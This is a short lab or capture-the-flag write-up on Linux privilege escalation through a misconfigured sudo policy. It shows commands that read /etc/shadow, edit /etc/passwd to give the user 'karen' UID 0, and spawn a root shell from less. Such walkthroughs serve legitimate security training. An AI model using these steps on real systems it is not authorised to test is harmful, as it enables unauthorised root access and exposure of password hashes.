# Privilege Escalation with SUDO

## Access

We log in via SSH with the same credentials.

## Enumeration

A bad configuration in `sudo` can have really bad consequences, so let's check if it's well configured. With `sudo -l` we find out what commands we can run with root privilege.

```bash
sudo -l
```

In this case, the allowed commands are:

### `/usr/bin/find`

If we type:

```bash
sudo find / -name flag2.txt
```

we find the flag located in `/home/ubuntu`.

### `/usr/bin/nano`

This is a big advantage, because we can view sensitive files that normally require root, just by typing:

```bash
sudo nano /etc/shadow
```

In this case, let's instead open `/etc/passwd` and locate our user `karen`:

```bash
sudo nano /etc/passwd
```

We notice a big vulnerability: we can change karen's UID and GID from a normal user:

```
karen:x:1001:1001::/home/karen:/bin/sh
```

to UID/GID `0` (root):

```
karen:x:0:0::/home/karen:/bin/sh
```

We save the file, log in again as karen:

```bash
su karen
```

And now, since the UID is `0`, karen effectively **is root**.

### `/usr/bin/less`

*(Also abusable — `less` can spawn a shell via `!bash` or `!/bin/sh` from within its pager, inheriting root privileges if run via sudo.)*

## Conclusion

We got root as a consequence of a bad `sudo` configuration — specifically, allowing unrestricted access to editors and file utilities (`nano`, `find`, `less`) that can read/write sensitive files or spawn shells.
